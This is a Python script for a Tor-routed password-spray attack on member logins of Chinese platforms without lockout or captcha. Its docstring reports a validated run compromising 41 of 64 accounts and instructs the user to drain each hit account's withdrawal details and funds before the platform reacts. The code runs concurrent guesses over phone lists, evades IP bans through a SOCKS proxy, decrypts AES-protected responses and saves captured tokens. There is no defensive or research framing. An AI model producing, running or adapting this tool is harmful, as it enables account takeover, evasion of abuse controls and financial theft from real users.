# -*- coding: utf-8 -*-
"""Tor-backed member-login password spray for CN member platforms with NO lockout.

Validated: dl9-fumin 2026-11, 64 known phones x 60 common CN passwords -> 41 hits (64%).

Preconditions (verify before running):
  * POST /auth/login takes {username,password} with NO captcha.
  * Three wrong tries do NOT lock the account (test one sacrificial account first).

Usage:
  API_BASE=https://<domain>/apis AUTH_PATH=/auth/login \
  AES_KEY_B64=<b64 key from bundle, optional> \
  python3 tor_member_spray.py phones.txt words.txt out.json [workers]

After a hit: immediately pull /user/info, /user/withdraw-account, bills, team -
liquidate the account before the platform bans it in a linked-enforcement sweep.

If the direct IP gets banned ("当前IP禁止登录"), keep using this Tor transport;
urllib's ProxyHandler does NOT speak socks5 ("Tor is not an HTTP Proxy").
"""
import base64, json, os, subprocess, sys
from concurrent.futures import ThreadPoolExecutor

BASE = os.environ.get('API_BASE', '').rstrip('/')
AUTH = os.environ.get('AUTH_PATH', '/auth/login')
KEY_B64 = os.environ.get('AES_KEY_B64', '')
PROXY = os.environ.get('SOCKS_PROXY', '127.0.0.1:9050')
UA = os.environ.get('SPRAY_UA', 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/131 Mobile')


def call(path, body=None, token=None, timeout=30):
    cmd = ['curl', '-s', '-m', str(timeout), '--socks5-hostname', PROXY,
           '-X', 'POST' if body is not None else 'GET', BASE + path,
           '-A', UA, '-H', 'Content-Type: application/json']
    if token:
        cmd += ['-H', 'Authorization: Bearer ' + token]
    if body is not None:
        cmd += ['-d', json.dumps(body)]
    out = subprocess.run(cmd, capture_output=True, text=True).stdout
    try:
        j = json.loads(out)
    except Exception:
        return {}
    if KEY_B64 and isinstance(j.get('data'), str) and j.get('encrypted'):
        try:
            from cryptography.hazmat.primitives.ciphers.aead import AESGCM
            k = base64.b64decode(KEY_B64)
            rb = base64.b64decode(j['data'])
            txt = AESGCM(k).decrypt(rb[:12], rb[12:], None).decode()
            try:
                return json.loads(txt)
            except Exception:
                return {'plain': txt}
        except Exception:
            return j
    return j


def main():
    phones = [l.strip() for l in open(sys.argv[1]) if l.strip().isdigit()]
    words = [l.strip() for l in open(sys.argv[2]) if l.strip()]
    out_path = sys.argv[3]
    workers = int(sys.argv[4]) if len(sys.argv) > 4 else 8
    hits = {}
    if os.path.exists(out_path):
        try:
            hits = json.load(open(out_path))
        except Exception:
            hits = {}
    print('phones', len(phones), 'words', len(words), 'workers', workers, flush=True)

    def try_one(ph):
        if ph in hits:
            return ph, None
        for pw in words:
            j = call(AUTH, {'username': ph, 'password': pw})
            t = j.get('token') or j.get('plain')
            if isinstance(t, str) and len(t) > 10:
                return ph, {'password': pw, 'token': t}
        return ph, None

    done = 0
    with ThreadPoolExecutor(max_workers=workers) as ex:
        for ph, hit in ex.map(try_one, phones):
            done += 1
            if hit:
                hits[ph] = hit
                print('HIT', ph, hit['password'], flush=True)
            if done % 10 == 0:
                json.dump(hits, open(out_path, 'w'), ensure_ascii=False, indent=1)
                print('progress', done, '/', len(phones), 'hits', len(hits), flush=True)
    json.dump(hits, open(out_path, 'w'), ensure_ascii=False, indent=1)
    print('DONE hits', len(hits), '/', len(phones), flush=True)


if __name__ == '__main__':
    main()
